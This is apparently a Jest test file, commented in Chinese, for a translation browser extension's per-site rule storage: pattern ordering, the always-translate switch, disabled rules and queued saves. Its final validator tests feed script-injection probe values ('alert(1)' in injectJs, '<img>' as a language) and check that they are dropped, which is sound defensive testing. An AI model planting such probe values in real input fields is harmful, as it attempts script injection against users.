    // 比較小的範圍不管怎麼寫，都留在前面；不然它自己的設定就被新的這一條蓋掉了
    test.each([
      ["github.com*issues", "https://github.com/foo", "github.com"],
      ["https://gist.github.com/", "https://github.com/foo", "github.com"],
      ["*://*.gist.github.com/*", "https://github.com/foo", "github.com"],
      [
        "www.youtube.com/live_chat",
        "https://www.youtube.com/watch?v=1",
        "www.youtube.com",
      ],
      ["localhost:3000", "http://localhost:8080/a", "localhost"],
      ["localhost:*", "http://localhost/a", "localhost"],
      ["localhost:3000/docs", "http://localhost:8080/a", "localhost"],
      ["192.168.1.1:8080", "http://192.168.1.1/a", "192.168.1.1"],
      // 開頭是 *、://，或在 ?、# 的地方才接下去的
      ["*github.com/*/issues*", "https://github.com/foo", "github.com"],
      ["://github.com/foo", "https://github.com/bar", "github.com"],
      ["http*github.com/foo", "https://github.com/bar", "github.com"],
      ["*readnow.kobo.com*", "https://www.kobo.com/tw", "*.kobo.com"],
      ["*www.dropbox.com*", "https://paper.dropbox.com/a", "*.dropbox.com"],
      ["x.kobo.com*", "https://readnow.kobo.com/a", "*.kobo.com"],
      ["github.com?tab=issues", "https://github.com/foo", "github.com"],
      ["gist.github.com#top", "https://github.com/foo", "github.com"],
      // 內網只有一個字的主機，選項是 http://nas/
      ["nas/photos", "http://nas/a", "http://nas/"],
      ["*://nas/photos*", "http://nas/a", "http://nas/"],
      // 本機檔案照舊比對整串網址：article.txt 的規則連 my-article.txt 都會套用到
      ["my-article.txt", "file:///books/article.txt", "article.txt"],
      ["/books/article.txt", "file:///docs/article.txt", "article.txt"],
    ])(
      "a smaller range written as %s stays in front",
      async (narrow, href, pattern) => {
        const own = { ...DEFAULT_RULE, pattern: narrow, terms: "alpha,beta" };
        getRulesWithDefault.mockResolvedValue([own]);

        await saveRule({ href, pattern, values: { transOnly: "true" } });

        const [saved] = setRules.mock.calls[0];
        expect(saved.map((rule) => rule.pattern)).toEqual([narrow, pattern]);
        expect(saved[0]).toEqual(own);
      }
    );

    // 開頭是 * 的規則沒有認出來是比較小的範圍時，內容會整份複製給 github.com：整個網站都跟著自動翻譯
    test("a rule for some pages of the site does not spread its automatic translation", async () => {
      const issues = personal({
        pattern: "*github.com/*/issues*",
        transOpen: "true",
        terms: "issue,議題",
      });
      stored = [issues, GLOBAL];

      await saveRule({
        href: "https://github.com/a/b/issues/1",
        pattern: "github.com",
        values: { transOnly: "true" },
      });

      const opens = async (href) => (await matchRule(href, SETTING)).transOpen;
      expect(await opens("https://github.com/a/b/issues/2")).toBe("true");
      expect(await opens("https://github.com/settings/profile")).toBe("false");
    });

    // 一樣大或更大的範圍不管怎麼寫，都排在新的這一條後面，剛存的才會生效；它自己一個字都不改
    test.each([
      ["*github.com*", "https://github.com/foo", "github.com"],
      ["read.amazon.*", "https://read.amazon.com/a", "read.amazon.com"],
      // *.com 不能當成 x.com 這個網站
      ["*://*.com/*", "https://x.com/home", "x.com"],
      ["*://nas/*", "http://nas/a", "http://nas/"],
      ["nas", "http://nas/a", "http://nas/"],
    ])(
      "a range as large as the new one, or larger, written as %s goes behind it",
      async (written, href, pattern) => {
        const large = personal({ pattern: written, terms: "alpha,beta" });
        stored = [large, GLOBAL];

        await saveRule({ href, pattern, values: { transOnly: "true" } });

        expect(patterns()).toEqual([pattern, written, "*"]);
        expect(stored[0]).toMatchObject({
          transOnly: "true",
          terms: "alpha,beta",
        });
        expect(stored[1]).toBe(large);
      }
    );

    test("goes before an even broader rule and keeps that rule's other settings", async () => {
      const book = personal(BOOK_RULE);
      const broadest = personal({ pattern: "kobo.com", terms: "Kobo=樂天" });
      stored = [book, broadest, GLOBAL];

      await rememberWide(READER);

      expect(patterns()).toEqual([
        "readnow.kobo.com",
        "*.kobo.com",
        "kobo.com",
        "*",
      ]);
      expect(stored[1]).toMatchObject({
        terms: "Kobo=樂天",
        toLang: "ja",
        transOpen: "*",
      });
      expect(stored[2]).toBe(broadest);
    });

    test("an existing rule for the broader site is updated behind this site's own rule", async () => {
      const book = personal(BOOK_RULE);
      const wide = personal({ pattern: "*.kobo.com", textStyle: "dash_box" });
      stored = [book, wide, GLOBAL];

      await rememberWide(READER);

      expect(stored).toEqual([
        { ...book, toLang: "ja" },
        { ...wide, toLang: "ja" },
        GLOBAL,
      ]);
    });

    test.each([
      [
        "a port inside every port of the host",
        "localhost:3000",
        "http://localhost:4000/a",
        "localhost:*",
        "http://localhost:3000/b",
      ],
      [
        "a file inside its folder",
        "/Users/me/book/one.html",
        "file:///Users/me/book/two.html",
        "/Users/me/book/*",
        "file:///Users/me/book/one.html",
      ],
    ])("%s is recognised too", async (_, own, href, wide, ownHref) => {
      stored = [personal({ pattern: own, transOpen: "true" }), GLOBAL];

      await saveRule({ href, pattern: wide, values: { toLang: "ja" } });

      expect(patterns()).toEqual([own, wide, "*"]);
      expect((await matchRule(ownHref, SETTING)).transOpen).toBe("true");
    });
  });

  // 「記住本站設定」不送 transOpen（見 PopupCont.js）：「一律翻譯這個網站」原本開著就還是開著
  test.each([
    ["updating the rule the switch made", "readnow.kobo.com"],
    ["adding a rule for a narrower site", "*.kobo.com"],
  ])("without transOpen, %s keeps translating automatically", async (_, on) => {
    stored = [personal({ pattern: on, transOpen: "true" }), GLOBAL];

    await saveRule({
      href: READER,
      pattern: "readnow.kobo.com",
      values: { toLang: "ja" },
    });

    expect(stored[0]).toMatchObject({
      pattern: "readnow.kobo.com",
      transOpen: "true",
      toLang: "ja",
    });
  });

  test("saving a subdomain leaves a broader personal rule alone and keeps its other settings", async () => {
    const broad = personal({
      pattern: "kobo.com",
      terms: "Kobo=樂天",
      apiSlug: "deepl",
    });
    stored = [broad, GLOBAL];

    const result = await saveRule({
      href: READER,
      pattern: "readnow.kobo.com",
      values: { toLang: "ja" },
    });

    expect(result).toEqual({ pattern: "readnow.kobo.com", removed: false });
    expect(stored).toHaveLength(3);
    expect(stored[0]).toMatchObject({
      pattern: "readnow.kobo.com",
      terms: "Kobo=樂天",
      apiSlug: "deepl",
      toLang: "ja",
    });
    // 原本那條一個字都沒改
    expect(stored[1]).toBe(broad);
    expect((await matchRule(READER, SETTING)).terms).toBe("Kobo=樂天");
  });

  test("an existing rule with exactly this pattern is updated where it is", async () => {
    const other = personal({ pattern: "example.org" });
    const exact = personal({
      pattern: "readnow.kobo.com",
      terms: "a=b",
      toLang: "ja",
      transOnly: "true",
    });
    stored = [other, exact, GLOBAL];

    await saveRule({
      href: READER,
      pattern: "readnow.kobo.com",
      values: { toLang: "ko" },
    });

    expect(stored).toHaveLength(3);
    expect(stored[0]).toBe(other);
    expect(stored[1]).toEqual({ ...exact, toLang: "ko" });
  });

  test("a same-pattern rule that takes effect again does not start translating by itself", async () => {
    // 舊版在 Kobo 商店頁存 *.kobo.com，會排到書自己的規則前面，書就不再自動翻譯
    const broad = personal({ pattern: "*.kobo.com" });
    const book = personal({ pattern: "readnow.kobo.com", transOpen: "true" });
    stored = [broad, book, GLOBAL];

    await saveRule({
      href: READER,
      pattern: "readnow.kobo.com",
      values: { toLang: "ja" },
    });

    expect(stored).toEqual([
      { ...book, transOpen: "*", toLang: "ja" },
      broad,
      GLOBAL,
    ]);
    expect((await getSiteRuleState(READER)).transOpen).toBe(false);
  });

  test("a same-pattern rule hidden behind a broader one keeps its own content and moves to the front", async () => {
    const broad = personal({ pattern: "kobo.com", terms: "Kobo=樂天" });
    const hidden = personal({
      pattern: "readnow.kobo.com",
      terms: "old",
      selector: "p.mine",
    });
    stored = [broad, hidden, GLOBAL];

    await saveRule({
      href: READER,
      pattern: "readnow.kobo.com",
      values: { toLang: "ja" },
    });

    // 網域不能重複；改的是使用者自己那條，搬到前面才真的生效
    expect(stored.map((rule) => rule.pattern)).toEqual([
      "readnow.kobo.com",
      "kobo.com",
      "*",
    ]);
    expect(stored[0]).toEqual({ ...hidden, toLang: "ja" });
    expect(stored[1]).toBe(broad);
    expect((await matchRule(READER, SETTING)).toLang).toBe("ja");
  });

  describe("a same-pattern rule the user disabled", () => {
    const disabled = personal({
      pattern: "readnow.kobo.com",
      enabled: false,
      selector: "p.frozen",
      terms: "mine",
    });

    test.each([
      // 第三欄：前面有沒有一條比較寬、正在套用的個人規則（每一列都要給齊，test.each 才不會把它當成 done）
      ["記住本站設定", { values: { toLang: "ja" } }, false],
      ["記住本站設定 under a broader rule", { values: { toLang: "ja" } }, true],
      [
        "the switch turned on",
        { values: { transOpen: "true" }, inPlace: true },
        false,
      ],
    ])(
      "%s: refuses instead of re-enabling or dropping it",
      async (_, extra, withBroad) => {
        const broad = personal({ pattern: "kobo.com", terms: "Kobo=樂天" });
        stored = withBroad ? [broad, disabled, GLOBAL] : [disabled, GLOBAL];
        const before = stored;
        const syncRules = jest.fn();

        await expect(
          saveRule(
            { href: READER, pattern: "readnow.kobo.com", ...extra },
            syncRules
          )
        ).rejects.toThrow(SAVE_RULE_DISABLED_ERROR);

        expect(setRules).not.toHaveBeenCalled();
        expect(syncRules).not.toHaveBeenCalled();
        expect(stored).toBe(before);
        expect((await matchRule(READER, SETTING)).selector).not.toContain(
          "p.frozen"
        );
      }
    );

    test("the switch on a broader rule that applies still edits that rule only", async () => {
      const broad = personal({ pattern: "*.kobo.com" });
      stored = [broad, disabled, GLOBAL];

      await saveRule({
        href: READER,
        pattern: "readnow.kobo.com",
        values: { transOpen: "true" },
        inPlace: true,
      });

      expect(stored).toEqual([
        { ...broad, transOpen: "true" },
        disabled,
        GLOBAL,
      ]);
    });
  });

  test.each([
    ["no page url", { pattern: "example.com", values: { toLang: "ja" } }],
    [
      "the global pattern",
      { href: NEWS, pattern: "*", values: { toLang: "ja" } },
    ],
    [
      "nothing the panel can change",
      { href: NEWS, pattern: "news.example.com", values: { injectCss: "x" } },
    ],
  ])("refuses %s and stores nothing", async (_, params) => {
    const syncRules = jest.fn();

    await expect(saveRule(params, syncRules)).rejects.toThrow();

    expect(setRules).not.toHaveBeenCalled();
    expect(syncRules).not.toHaveBeenCalled();
  });

  describe("the always-translate switch (inPlace)", () => {
    const turn = (href, pattern, on) =>
      saveRule({
        href,
        pattern,
        values: { transOpen: on ? "true" : "false" },
        inPlace: true,
      });

    test("adds a minimal rule; the built-in Kobo selectors keep applying", async () => {
      expect(await getSiteRuleState(READER)).toEqual({
        transOpen: false,
        pattern: "",
        autoPatterns: [],
      });

      await turn(READER, "readnow.kobo.com", true);

      expect(stored).toEqual([
        { ...DEFAULT_RULE, pattern: "readnow.kobo.com", transOpen: "true" },
        GLOBAL,
      ]);
      expect(await getSiteRuleState(READER)).toEqual({
        transOpen: true,
        pattern: "readnow.kobo.com",
        autoPatterns: ["readnow.kobo.com"],
      });
      const rule = await matchRule(READER, SETTING);
      expect(rule.transOpen).toBe("true");
      expect(rule.ignoreSelector).toContain("#root");
    });

    test("changes only transOpen on the broader personal rule that applies to the page", async () => {
      const broad = personal({ pattern: "*.kobo.com", terms: "Kobo=樂天" });
      const other = personal({ pattern: "example.org" });
      stored = [other, broad, GLOBAL];

      const result = await turn(READER, "readnow.kobo.com", true);

      expect(result).toEqual({ pattern: "*.kobo.com", removed: false });
      expect(stored).toEqual([other, { ...broad, transOpen: "true" }, GLOBAL]);
    });

    test("off writes false where the subscription would translate automatically", async () => {
      expect((await getSiteRuleState(NEWS)).transOpen).toBe(true);

      await turn(NEWS, "news.example.com", false);

      expect(stored[0]).toMatchObject({
        pattern: "news.example.com",
        transOpen: "false",
      });
      expect((await getSiteRuleState(NEWS)).transOpen).toBe(false);
      expect((await matchRule(NEWS, SETTING)).transOpen).toBe("false");
    });

    test("off removes a rule that only the switch had set", async () => {
      await turn(READER, "readnow.kobo.com", true);

      const result = await turn(READER, "readnow.kobo.com", false);

      expect(result).toEqual({ pattern: "readnow.kobo.com", removed: true });
      expect(stored).toEqual([GLOBAL]);
      expect((await getSiteRuleState(READER)).transOpen).toBe(false);
    });

    // 以前 x.com 那條規則連 dropbox.com 都管：在 dropbox.com 看到的是「已經打開」，按下去改的也是 x.com 那一條
    test("a rule for another site whose name only ends the same way is left alone", async () => {
      const other = { ...DEFAULT_RULE, pattern: "x.com", transOpen: "true" };
      const href = "https://www.dropbox.com/home";
      getRulesWithDefault.mockResolvedValue([other]);
      await expect(getSiteRuleState(href)).resolves.toEqual({
        transOpen: false,
        pattern: "",
        autoPatterns: [],
      });

      await saveRule({
        href,
        pattern: "www.dropbox.com",
        values: { transOpen: "true" },
        inPlace: true,
      });
      const [saved] = setRules.mock.calls[0];
      expect(saved).toHaveLength(2);
      expect(saved).toContainEqual(other);
      expect(saved.find((rule) => rule.pattern === "www.dropbox.com")).toEqual({
        ...DEFAULT_RULE,
        pattern: "www.dropbox.com",
        transOpen: "true",
      });
    });

    // 「有沒有被前面那一條蓋住」也要一段一段比：前面那一條裡的 x.com 沒有蓋住 *.dropbox.com
    test("a rule for several sites is not mistaken for one that hides the rule behind it", async () => {
      const several = {
        ...DEFAULT_RULE,
        pattern: "x.com, home.dropbox.com",
        terms: "alpha,beta",
      };
      const whole = { ...DEFAULT_RULE, pattern: "*.dropbox.com", terms: "c,d" };
      getRulesWithDefault.mockResolvedValue([several, whole]);

      await saveRule({
        href: "https://home.dropbox.com/a",
        pattern: "*.dropbox.com",
        values: { transOpen: "true" },
        inPlace: true,
      });

      expect(setRules.mock.calls[0][0]).toEqual([
        { ...several, transOpen: "true" },
        whole,
      ]);
    });

    test("off with no personal rule and nothing to override stores nothing", async () => {
      const syncRules = jest.fn();

      const result = await saveRule(
        {
          href: READER,
          pattern: "readnow.kobo.com",
          values: { transOpen: "false" },
          inPlace: true,
        },
        syncRules
      );

      expect(result).toEqual({ pattern: "readnow.kobo.com", removed: false });
      expect(setRules).not.toHaveBeenCalled();
      expect(syncRules).not.toHaveBeenCalled();
      expect(stored).toEqual([GLOBAL]);
    });

    // 以前「記住本站設定」選比較大的範圍時，會把自動翻譯一起抄過去，留下大小兩條都是開的
    test.each([
      ["the broader rule first", ["*.kobo.com", "readnow.kobo.com"]],
      ["the site's own rule first", ["readnow.kobo.com", "*.kobo.com"]],
    ])(
      "off really turns it off when two rules translate automatically: %s",
      async (_, order) => {
        stored = [
          ...order.map((pattern) => personal({ pattern, transOpen: "true" })),
          GLOBAL,
        ];
        const broad = stored.find((rule) => rule.pattern === "*.kobo.com");

        const result = await turn(READER, "readnow.kobo.com", false);

        // 改的都是這個網站自己的那一條，排在前面；別的網站照舊
        expect(result).toEqual({ pattern: "readnow.kobo.com", removed: false });
        expect(stored.map((rule) => rule.pattern)).toEqual([
          "readnow.kobo.com",
          "*.kobo.com",
          "*",
        ]);
        expect(stored[1]).toBe(broad);
        expect((await getSiteRuleState(READER)).transOpen).toBe(false);
        expect((await matchRule(READER, SETTING)).transOpen).toBe("false");
        expect((await getSiteRuleState(STORE)).transOpen).toBe(true);
      }
    );

    test("off is stored outright when another rule that covers the site is on", async () => {
      const [first, second] = ["*.kobo.com", "kobo.com"].map((pattern) =>
        personal({ pattern, transOpen: "true" })
      );
      stored = [first, second, GLOBAL];

      // 拿掉第一條只會露出第二條：明確存成關閉
      const result = await turn(READER, "*.kobo.com", false);

      expect(result).toEqual({ pattern: "*.kobo.com", removed: false });
      expect(stored).toEqual([
        { ...first, transOpen: "false" },
        second,
        GLOBAL,
      ]);
      expect((await getSiteRuleState(READER)).transOpen).toBe(false);
    });

    test("one press turns it on, even if removing the off rule would uncover another off rule", async () => {
      const everywhere = { ...GLOBAL, transOpen: "true" };
      const [first, second] = ["*.kobo.com", "kobo.com"].map((pattern) =>
        personal({ pattern, transOpen: "false" })
      );
      stored = [first, second, everywhere];

      const result = await turn(READER, "readnow.kobo.com", true);

      expect(result).toEqual({ pattern: "*.kobo.com", removed: false });
      expect((await getSiteRuleState(READER)).transOpen).toBe(true);
    });

    // 舊版在 Kobo 商店頁存 *.kobo.com，會排到書自己的規則前面。以前在書裡打開「一律翻譯」，
    // 改到的是前面那一條：書的規則照樣沒有作用，商店頁卻開始自動翻譯
    test("on goes to the site's own rule when an older version left a broader one in front of it", async () => {
      const broad = personal({ pattern: "*.kobo.com", toLang: "ja" });
      const book = personal({
        pattern: "readnow.kobo.com",
        transOpen: "true",
        transOnly: "true",
      });
      stored = [broad, book, GLOBAL];
      expect((await getSiteRuleState(READER)).transOpen).toBe(false);

      const result = await turn(READER, "readnow.kobo.com", true);

      expect(result).toEqual({ pattern: "readnow.kobo.com", removed: false });
      expect(stored).toEqual([book, broad, GLOBAL]);
      expect(await matchRule(READER, SETTING)).toMatchObject({
        transOpen: "true",
        transOnly: "true",
      });
      expect((await getSiteRuleState(STORE)).transOpen).toBe(false);
    });

    // 打開時「隱藏原文」「滑鼠停留時顯示原文」跟著一起記住（見 PopupCont.js），關掉時要能整條收回去
    describe("the hide-original switches that are saved along with it", () => {
      const save = (values, href = READER, pattern = "readnow.kobo.com") =>
        saveRule({ href, pattern, values, inPlace: true });
      const ON = {
        transOpen: "true",
        transOnly: "true",
        transOnlyRevert: "true",
      };

      test("on stores them too; off removes the whole rule again", async () => {
        await save(ON);
        expect(stored).toEqual([
          { ...DEFAULT_RULE, pattern: "readnow.kobo.com", ...ON },
          GLOBAL,
        ]);
        expect(await matchRule(READER, SETTING)).toMatchObject(ON);

        const result = await save({ transOpen: "false" });

        expect(result).toEqual({ pattern: "readnow.kobo.com", removed: true });
        expect(stored).toEqual([GLOBAL]);
      });

      test("off also removes a rule saved for a wildcard the panel offers", async () => {
        await save(ON, READER, "*.kobo.com");
        expect(stored[0].pattern).toBe("*.kobo.com");

        // 重新打開面板，「套用到哪個網站」又回到第一項
        await save({ transOpen: "false" });

        expect(stored).toEqual([GLOBAL]);
      });

      // 2.3.x 的面板還存過兩種現在不給的寫法：http://nas/ 存成 nas（比對整串網址，連 nasa.gov 都算），
      // foo.com.tw 可以選 *.com.tw。留下來的話，「隱藏原文」會跟著套用到那些網站
      test.each([
        ["nas", "http://nas/photos", "http://nas/"],
        ["nas", "http://nas:8080/photos", "nas:8080"],
        ["*.com.tw", "https://foo.com.tw/a", "foo.com.tw"],
      ])(
        "off also removes %s on %s, a rule only an older panel could save",
        async (older, href, option) => {
          stored = [personal({ pattern: older, ...ON }), GLOBAL];

          await save({ transOpen: "false" }, href, option);

          expect(stored).toEqual([GLOBAL]);
        }
      );

      test("changing one of them keeps the rest of the rule", async () => {
        await save(ON);

        await save({ transOnly: "false" });

        expect(stored[0]).toMatchObject({
          transOpen: "true",
          transOnly: "*",
          transOnlyRevert: "true",
        });
      });

      test("off leaves a rule with any other setting as it is, hide original included", async () => {
        const remembered = personal({
          pattern: "readnow.kobo.com",
          ...ON,
          textStyle: "dash_box",
        });
        stored = [remembered, GLOBAL];

        const result = await save({ transOpen: "false" });

        expect(result.removed).toBe(false);
        expect(stored).toEqual([{ ...remembered, transOpen: "*" }, GLOBAL]);
      });

      // 開關只會寫出「套用到哪個網站」選單裡的網域：其他寫法是使用者在設定頁自己寫的
      test("off does not take back hide original from a rule the user wrote for several sites", async () => {
        const written = personal({
          pattern: "readnow.kobo.com, news.example.com",
          transOpen: "true",
          transOnly: "true",
        });
        stored = [written, GLOBAL];

        const result = await save({ transOpen: "false" });

        expect(result.removed).toBe(false);
        expect(stored).toEqual([{ ...written, transOpen: "*" }, GLOBAL]);
      });

      // *.com 是全部的 .com 網站，面板從來寫不出來
      test("off does not take back hide original from a rule the user wrote for every .com", async () => {
        const written = personal({ pattern: "*.com", ...ON });
        stored = [written, GLOBAL];

        await save(
          { transOpen: "false" },
          "https://example.com/a",
          "example.com"
        );

        expect(stored).toEqual([{ ...written, transOpen: "*" }, GLOBAL]);
      });

      test("off on a site the subscription translates automatically leaves only the off", async () => {
        await save({ transOnly: "true" }, NEWS, "news.example.com");
        expect(stored[0]).toMatchObject({ transOpen: "*", transOnly: "true" });

        await save({ transOpen: "false" }, NEWS, "news.example.com");

        expect(stored).toEqual([
          { ...DEFAULT_RULE, pattern: "news.example.com", transOpen: "false" },
          GLOBAL,
        ]);
      });
    });

    // 這個網站自己有規則時，選 *.網域 打開會存成兩條（見上面 remembering for a broader site）。
    // 一樣選 *.網域 關掉時只關自己那一條的話，別的子網域還是一打開就翻譯、一直花錢
    describe("a broader site picked again to turn it off", () => {
      const BLOG = "https://blog.example.com/post";
      const open = (pattern) =>
        saveRule({ href: NEWS, pattern, values: { transOpen: "true" } });
      const isOn = async (href) => (await getSiteRuleState(href)).transOpen;

      beforeEach(() => {
        // 這裡不要訂閱源自動翻譯的那一條
        loadOrFetchSubRules.mockResolvedValue(COCOGO_ONLY_RULES);
      });

      test("on, then off: other subdomains stop too, and each rule keeps its own settings", async () => {
        const remembered = personal({
          pattern: "news.example.com",
          hasRichText: "false",
        });
        stored = [remembered, GLOBAL];
        await open("*.example.com");
        expect(await Promise.all([NEWS, BLOG].map(isOn))).toEqual([true, true]);
        // 面板的說明靠這個知道：還選著 *. 時按下去，整個網域都會關
        expect(await getSiteRuleState(NEWS)).toEqual({
          transOpen: true,
          pattern: "news.example.com",
          autoPatterns: ["news.example.com", "*.example.com"],
        });

        const result = await turn(NEWS, "*.example.com", false);

        // 提示寫的是選的那個範圍；*. 那一條是開關自己存的，關掉就整條收回
        expect(result).toEqual({ pattern: "*.example.com", removed: true });
        expect(stored).toEqual([remembered, GLOBAL]);
        expect(await Promise.all([NEWS, BLOG].map(isOn))).toEqual([
          false,
          false,
        ]);
      });

      test("both rules came from the switch: both go away", async () => {
        stored = [
          personal({ pattern: "news.example.com", transOpen: "true" }),
          personal({
            pattern: "*.example.com",
            transOpen: "true",
            transOnly: "true",
          }),
          GLOBAL,
        ];

        await turn(NEWS, "*.example.com", false);

        expect(stored).toEqual([GLOBAL]);
      });

      test("settings in the broader rule stay, only its automatic translation ends", async () => {
        const broad = personal({
          pattern: "*.example.com",
          transOpen: "true",
          terms: "harbor=港口",
        });
        stored = [
          personal({ pattern: "news.example.com", transOpen: "true" }),
          broad,
          GLOBAL,
        ];

        const result = await turn(NEWS, "*.example.com", false);

        expect(result).toEqual({ pattern: "*.example.com", removed: false });
        expect(stored).toEqual([{ ...broad, transOpen: "*" }, GLOBAL]);
      });

      test("a third rule that would take over: the off is stored outright in both", async () => {
        const everywhere = personal({
          pattern: "example.com",
          transOpen: "true",
        });
        stored = [
          personal({ pattern: "news.example.com", transOpen: "true" }),
          personal({ pattern: "*.example.com", transOpen: "true" }),
          everywhere,
          GLOBAL,
        ];

        await turn(NEWS, "*.example.com", false);

        expect(stored.map((rule) => [rule.pattern, rule.transOpen])).toEqual([
          ["*.example.com", "false"],
          ["example.com", "true"],
          ["*", GLOBAL.transOpen],
        ]);
        expect(await Promise.all([NEWS, BLOG].map(isOn))).toEqual([
          false,
          false,
        ]);
      });

      // 說明只寫按下去真的會關的範圍
      test("rules that are off, disabled or not on the list are not reported as on", async () => {
        stored = [
          personal({ pattern: "news.example.com", transOpen: "true" }),
          personal({
            pattern: "*.example.com",
            enabled: false,
            transOpen: "true",
          }),
          personal({ pattern: "example.com", transOpen: "true" }),
          GLOBAL,
        ];
        const on = async () => (await getSiteRuleState(NEWS)).autoPatterns;
        expect(await on()).toEqual(["news.example.com"]);

        stored[1] = personal({ pattern: "*.example.com", transOpen: "false" });
        expect(await on()).toEqual(["news.example.com"]);
      });

      test("this site only: the broader rule stays on", async () => {
        const broad = personal({ pattern: "*.example.com", transOpen: "true" });
        stored = [
          personal({ pattern: "news.example.com", transOpen: "true" }),
          broad,
          GLOBAL,
        ];

        const result = await turn(NEWS, "news.example.com", false);

        expect(result).toEqual({ pattern: "news.example.com", removed: false });
        expect(stored[1]).toBe(broad);
        expect(await Promise.all([NEWS, BLOG].map(isOn))).toEqual([
          false,
          true,
        ]);
      });

      test("a broader rule that is not translating, or is switched off, is left alone", async () => {
        const own = personal({
          pattern: "news.example.com",
          transOpen: "true",
        });
        const quiet = personal({ pattern: "*.example.com", toLang: "ja" });
        stored = [own, quiet, GLOBAL];
        await turn(NEWS, "*.example.com", false);
        expect(stored).toEqual([quiet, GLOBAL]);

        const disabled = personal({
          pattern: "*.example.com",
          transOpen: "true",
          enabled: false,
        });
        stored = [own, disabled, GLOBAL];
        await turn(NEWS, "*.example.com", false);
        expect(stored).toEqual([disabled, GLOBAL]);
      });
    });

    test("off keeps a rule that has other settings and just inherits again", async () => {
      stored = [
        personal({
          pattern: "readnow.kobo.com",
          transOpen: "true",
          toLang: "ja",
        }),
        GLOBAL,
      ];

      const result = await turn(READER, "readnow.kobo.com", false);

      expect(result.removed).toBe(false);
      expect(stored[0]).toMatchObject({ transOpen: "*", toLang: "ja" });
    });
  });

  // 存規則是「先讀再寫」：面板上連按幾個開關，前一次還沒寫完，下一次就來了
  describe("saves that come in quick succession", () => {
    const flip = (values) =>
      saveRule({
        href: READER,
        pattern: "readnow.kobo.com",
        values,
        inPlace: true,
      });

    test("the last one wins and none of the others is lost, even if an earlier one reads slowly", async () => {
      let readFirst;
      getSettingWithDefault.mockReturnValueOnce(
        new Promise((resolve) => {
          readFirst = () => resolve(SETTING);
        })
      );

      const saves = [
        flip({ transOpen: "true" }),
        flip({ transOnly: "true" }),
        flip({ transOnlyRevert: "true" }),
        flip({ transOnly: "false" }),
      ];
      // 讓後面三次有機會先跑；沒有排隊的話，第一次最後才寫，會蓋掉它們
      await new Promise((resolve) => setTimeout(resolve, 0));
      expect(setRules).not.toHaveBeenCalled();
      readFirst();
      await Promise.all(saves);

      expect(stored).toEqual([
        {
          ...DEFAULT_RULE,
          pattern: "readnow.kobo.com",
          transOpen: "true",
          transOnlyRevert: "true",
        },
        GLOBAL,
      ]);
    });

    test("a failed save is reported to its caller and does not hold up the next one", async () => {
      setRules.mockRejectedValueOnce(new Error("storage quota"));

      const failed = flip({ transOpen: "true" });
      const next = flip({ transOnly: "true" });

      await expect(failed).rejects.toThrow("storage quota");
      await next;
      expect(stored[0]).toMatchObject({ transOpen: "*", transOnly: "true" });
    });
  });

  // Popup「隱藏原文」底下的「滑鼠停留時顯示原文」：和其他面板上的開關一樣存得進去，
  // 重新整理之後（含新的章節）照樣打開；延遲秒數面板改不到，不存
  test("the hover-to-show-original switch is saved like the other panel switches", async () => {
    const merged = await matchRule(READER, SETTING);
    expect(merged.transOnlyRevert).toBe("false");

    await saveRule({
      href: READER,
      pattern: "readnow.kobo.com",
      values: {
        ...merged,
        transOnly: "true",
        transOnlyRevert: "true",
        transOnlyRevertDelay: "0",
      },
    });

    expect(stored[0]).toMatchObject({
      pattern: "readnow.kobo.com",
      transOnly: "true",
      transOnlyRevert: "true",
      transOnlyRevertDelay: DEFAULT_RULE.transOnlyRevertDelay,
    });
    const after = await matchRule(READER, SETTING);
    expect(after.transOnlyRevert).toBe("true");
    expect(after.transOnlyRevertDelay).toBe(GLOBAL.transOnlyRevertDelay);

    // 關掉再存：和沿用的值一樣，存成 *（沿用）
    await saveRule({
      href: READER,
      pattern: "readnow.kobo.com",
      values: { transOnlyRevert: "false" },
    });
    expect(stored[0].transOnlyRevert).toBe("*");
    expect((await matchRule(READER, SETTING)).transOnlyRevert).toBe("false");
  });

  test("matchRule can leave out the personal rule to show what the site inherits", async () => {
    stored = [personal({ pattern: "readnow.kobo.com", toLang: "ja" }), GLOBAL];

    const full = await matchRule(READER, SETTING);
    const baseline = await matchRule(READER, SETTING, { skipPersonal: true });

    expect(full.toLang).toBe("ja");
    expect(baseline.toLang).toBe(GLOBAL.toLang);
    expect(baseline.ignoreSelector).toContain("#root");
  });
});

describe("pickSiteRuleValues", () => {
  test("keeps only the panel's fields with valid values", () => {
    expect(
      pickSiteRuleValues({
        apiSlug: "openai",
        fromLang: "en",
        toLang: "zh-TW",
        textStyle: "reading",
        transOpen: "true",
        transOnly: "false",
        autoScan: true, // 不是字串
        scanAll: "yes",
        hasRichText: "false",
        isPlainText: true,
        selector: "p",
        injectCss: "body{}",
        injectJs: "alert(1)",
      })
    ).toEqual({
      apiSlug: "openai",
      fromLang: "en",
      toLang: "zh-TW",
      textStyle: "reading",
      transOpen: "true",
      transOnly: "false",
      hasRichText: "false",
    });
  });

  test("drops unknown languages, empty or overlong names and non-objects", () => {
    expect(
      pickSiteRuleValues({
        fromLang: "<img>",
        toLang: "xx-YY",
        apiSlug: " ",
        textStyle: "s".repeat(201),
      })
    ).toEqual({});
    expect(pickSiteRuleValues(null)).toEqual({});
    expect(pickSiteRuleValues("transOpen=true")).toEqual({});
  });

  test("keeps the hover-to-show-original switch only as a flag string", () => {
    expect(
      pickSiteRuleValues({ transOnlyRevert: "true", transOnlyRevertDelay: "1" })
    ).toEqual({ transOnlyRevert: "true" });
    expect(pickSiteRuleValues({ transOnlyRevert: true })).toEqual({});
    expect(pickSiteRuleValues({ transOnlyRevert: "*" })).toEqual({});
  });
});
